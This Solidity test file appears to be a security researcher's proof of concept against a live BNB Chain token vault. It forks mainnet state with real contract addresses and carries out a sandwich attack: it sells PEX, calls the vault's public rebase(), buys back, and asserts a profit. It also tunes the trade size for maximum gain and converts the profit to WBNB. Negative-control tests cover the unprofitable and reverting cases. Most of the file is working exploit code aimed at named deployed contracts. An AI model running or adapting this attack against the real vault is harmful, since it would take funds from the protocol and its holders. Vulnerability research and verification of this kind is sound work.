// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function store(address,bytes32,bytes32) external;
    function warp(uint256) external;
    function snapshot() external returns (uint256);
    function revertTo(uint256) external returns (bool);
}
interface IERC20 {
    function balanceOf(address) external view returns(uint256);
    function totalSupply() external view returns(uint256);
    function allowance(address,address) external view returns(uint256);
    function approve(address,uint256) external returns(bool);
    function transfer(address,uint256) external returns(bool);
}
interface IUniswapV2Router {
    function swapExactTokensForTokens(uint amountIn,uint amountOutMin,address[] calldata path,address to,uint deadline) external returns(uint[] memory amounts);
}
interface IVault {
    function rebase() external;
    function getConfig(bytes32) external view returns(uint);
}
interface IPair {
    function getReserves() external view returns(uint112 reserve0,uint112 reserve1,uint32 ts);
    function totalSupply() external view returns(uint256);
    function balanceOf(address) external view returns(uint256);
    function swap(uint amount0Out, uint amount1Out, address to, bytes calldata data) external;
}

contract PearLiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant PEX = 0x6a0b66710567b6beb81A71F7e9466450a91a384b;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant MINE = 0xe85231a4Eaa69169c1DDE01dDDD933087aa0C272;
    address constant VAULT = 0x263e0910C8c1B77B80CB9947B0FAC3735a6FEf4C;
    address constant PAIR = 0x5ca96E8bDe0Bc587DaC9e02422Fd205b1102DAa4;
    address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
    address constant ATTACKER = address(0xBEEF);

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);
    event log_named_address(string key, address val);

    function assertEq(uint a,uint b,string memory m) internal pure { if(a!=b) revert(m); }
    function assertGt(uint a,uint b,string memory m) internal pure { if(!(a>b)) revert(m); }
    function assertLt(uint a,uint b,string memory m) internal pure { if(!(a<b)) revert(m); }

    function _fund(uint256 X) internal {
        bytes32 balSlot = keccak256(abi.encode(ATTACKER, uint256(3)));
        vm.store(PEX, balSlot, bytes32(X));
        require(IERC20(PEX).balanceOf(ATTACKER) == X, "fund");
    }

    function _sandwich(uint256 X, bool doRebase) internal returns(uint256 a0,uint256 a1,uint256 vaultWbnbSpent,uint256 minePexSpent,uint256 wbnbGot) {
        _fund(X);
        a0 = IERC20(PEX).balanceOf(ATTACKER);
        uint256 mineStart = IERC20(PEX).balanceOf(MINE);
        uint256 vaultStart = IERC20(WBNB).balanceOf(VAULT);
        vm.startPrank(ATTACKER);
        IERC20(PEX).approve(ROUTER, type(uint256).max);
        address[] memory pathSell = new address[](2);
        pathSell[0] = PEX; pathSell[1] = WBNB;
        IUniswapV2Router(ROUTER).swapExactTokensForTokens(X, 0, pathSell, ATTACKER, block.timestamp);
        wbnbGot = IERC20(WBNB).balanceOf(ATTACKER);
        if (doRebase) { IVault(VAULT).rebase(); }
        IERC20(WBNB).approve(ROUTER, type(uint256).max);
        address[] memory pathBuy = new address[](2);
        pathBuy[0] = WBNB; pathBuy[1] = PEX;
        IUniswapV2Router(ROUTER).swapExactTokensForTokens(wbnbGot, 0, pathBuy, ATTACKER, block.timestamp);
        vm.stopPrank();
        a1 = IERC20(PEX).balanceOf(ATTACKER);
        vaultWbnbSpent = vaultStart - IERC20(WBNB).balanceOf(VAULT);
        minePexSpent = mineStart - IERC20(PEX).balanceOf(MINE);
    }

    function test_state_live_matches() public {
        (uint112 r0,uint112 r1,uint32 ts) = IPair(PAIR).getReserves();
        emit log_named_uint("block", block.number);
        emit log_named_uint("pair_pex", uint256(r0));
        emit log_named_uint("pair_wbnb", uint256(r1));
        emit log_named_uint("pair_last_swap_ts", uint256(ts));
        emit log_named_uint("vault_wbnb", IERC20(WBNB).balanceOf(VAULT));
        emit log_named_uint("mine_pex", IERC20(PEX).balanceOf(MINE));
        emit log_named_uint("mine_allowance_vault", IERC20(PEX).allowance(MINE, VAULT));
        emit log_named_uint("rebase_time", IVault(VAULT).getConfig(bytes32("rebaseTime")));
        assertEq(uint256(r0), 16305096972152709681349553, "pair pex changed");
        assertEq(uint256(r1), 71358187686110894143, "pair wbnb changed");
        assertEq(IERC20(WBNB).balanceOf(VAULT), 82496981332158535595, "vault wbnb changed");
        assertEq(IERC20(PEX).balanceOf(MINE), 137132863358723232551427650, "mine pex changed");
        assertEq(IERC20(PEX).allowance(MINE,VAULT), 3985604750259591297040394, "allowance changed");
        assertEq(IVault(VAULT).getConfig(bytes32("rebaseTime")), 1680393600, "rebase time changed");
    }

    function test_negative_no_rebase_roundtrip_loses() public {
        uint256 X = 3_487_284_981892253910316606; // 3,487,284.98 PEX
        (uint256 a0,uint256 a1,,,uint256 wbnbGot) = _sandwich(X,false);
        emit log_named_uint("no_rebase_start_pex", a0);
        emit log_named_uint("no_rebase_end_pex", a1);
        emit log_named_uint("no_rebase_wbnb_got", wbnbGot);
        assertLt(a1, a0, "no-rebase roundtrip should lose fees");
    }

    function test_negative_direct_rebase_caller_nothing() public {
        uint256 vaultW0 = IERC20(WBNB).balanceOf(VAULT);
        uint256 pairW0 = IERC20(WBNB).balanceOf(PAIR);
        uint256 pairP0 = IERC20(PEX).balanceOf(PAIR);
        uint256 mineP0 = IERC20(PEX).balanceOf(MINE);
        uint256 vaultLp0 = IPair(PAIR).balanceOf(VAULT);
        vm.prank(ATTACKER);
        IVault(VAULT).rebase();
        emit log_named_uint("direct_caller_wbnb", IERC20(WBNB).balanceOf(ATTACKER));
        emit log_named_uint("direct_caller_pex", IERC20(PEX).balanceOf(ATTACKER));
        emit log_named_uint("direct_vault_wbnb_spent", vaultW0-IERC20(WBNB).balanceOf(VAULT));
        emit log_named_uint("direct_mine_pex_spent", mineP0-IERC20(PEX).balanceOf(MINE));
        emit log_named_uint("direct_pair_wbnb_added", IERC20(WBNB).balanceOf(PAIR)-pairW0);
        emit log_named_uint("direct_pair_pex_added", IERC20(PEX).balanceOf(PAIR)-pairP0);
        emit log_named_uint("direct_lp_minted_vault", IPair(PAIR).balanceOf(VAULT)-vaultLp0);
        assertEq(IERC20(WBNB).balanceOf(ATTACKER), 0, "caller got WBNB");
        assertEq(IERC20(PEX).balanceOf(ATTACKER), 0, "caller got PEX");
        assertGt(IERC20(PEX).balanceOf(PAIR)-pairP0, 0, "no pex added");
    }

    function test_negative_under_500_budget_unprofitable() public {
        // 250,000 PEX ~ $482 at pair spot $0.001927
        uint256 X = 250_000e18;
        (uint256 a0,uint256 a1,,,) = _sandwich(X,true);
        emit log_named_uint("under500_start_pex", a0);
        emit log_named_uint("under500_end_pex", a1);
        maybe_log_neg(a1,a0);
        assertLt(a1, a0, "250k PEX sandwich should lose");
    }
    function maybe_log_neg(uint256 a1,uint256 a0) internal {
        if (a1 < a0) emit log_named_uint("under500_loss_pex", a0-a1);
    }

    function test_poc_3_4m_reproduces() public {
        uint256 X = 3_400_000e18;
        (uint256 a0,uint256 a1,uint256 vw,uint256 mp,uint256 wg) = _sandwich(X,true);
        emit log_named_uint("poC_start_pex", a0);
        emit log_named_uint("poC_end_pex", a1);
        emit log_named_uint("poC_profit_pex", a1-a0);
        emit log_named_uint("poC_vault_wbnb_spent", vw);
        emit log_named_uint("poC_mine_pex_spent", mp);
        emit log_named_uint("poC_wbnb_sold", wg);
        assertEq(a1-a0, 85029864414096946121863, "dossier profit mismatch");
    }

    function test_max_optimized_and_realized_profit_slice() public {
        uint256 X = 3_487_284_981_892_253_910_316_606; // 3,487,284.981892253910316606 PEX
        uint256 snap = vm.snapshot();
        (uint256 a0,uint256 a1,uint256 vw,uint256 mp,uint256 wg) = _sandwich(X,true);
        uint256 profit = a1-a0;
        emit log_named_uint("max_X_pex", X);
        emit log_named_uint("max_profit_pex", profit);
        emit log_named_uint("max_vault_wbnb_spent", vw);
        emit log_named_uint("max_mine_pex_spent", mp);
        emit log_named_uint("max_wbnb_from_sell", wg);
        emit log_named_uint("max_allowance_remaining", IERC20(PEX).allowance(MINE,VAULT));
        uint256 pairWbnbAfter = IERC20(WBNB).balanceOf(PAIR);
        uint256 vaultWbnbAfter = IERC20(WBNB).balanceOf(VAULT);
        emit log_named_uint("max_pair_wbnb_after", pairWbnbAfter);
        emit log_named_uint("max_vault_wbnb_after", vaultWbnbAfter);
        assertGt(pairWbnbAfter, vaultWbnbAfter, "second rebase not immediately triggerable");
        assertGt(profit, 90000e18, "profit lower than expected");
        // Realize only the profit slice by selling it for WBNB
        vm.startPrank(ATTACKER);
        IERC20(PEX).approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0]=PEX; path[1]=WBNB;
        IUniswapV2Router(ROUTER).swapExactTokensForTokens(profit,0,path,ATTACKER,block.timestamp);
        vm.stopPrank();
        uint256 wbnbRealized = IERC20(WBNB).balanceOf(ATTACKER);
        emit log_named_uint("max_wbnb_realized_profit_slice", wbnbRealized);
        emit log_named_uint("max_attacker_final_pex", IERC20(PEX).balanceOf(ATTACKER));
        // revert for other tests not needed
        vm.revertTo(snap);
    }

    // Flash-swap reentrancy control: try to call rebase inside pair.swap callback
    function pancakeCall(address,uint,uint,bytes calldata) external {
        IVault(VAULT).rebase(); // should revert due pair lock when addLiquidity -> mint
    }
    function test_negative_same_pair_flashswap_rebase_reverts() public {
        // borrow 1 PEX from pair; callback tries Vault.rebase() which calls router.addLiquidity -> pair.mint locked
        bool reverted=false;
        string memory reason="";
        try IPair(PAIR).swap(0, 1e18, address(this), hex"01") {
        } catch Error(string memory r) { reverted=true; reason=r; }
        catch (bytes memory) { reverted=true; reason="unknown"; }
        emit log_named_string("flashswap_reverted", reverted ? "yes" : "no");
        emit log_named_string("flashswap_revert_reason", reason);
        assertGt(reverted ? 1 : 0, 0, "flash swap rebase unexpectedly succeeded");
    }
}
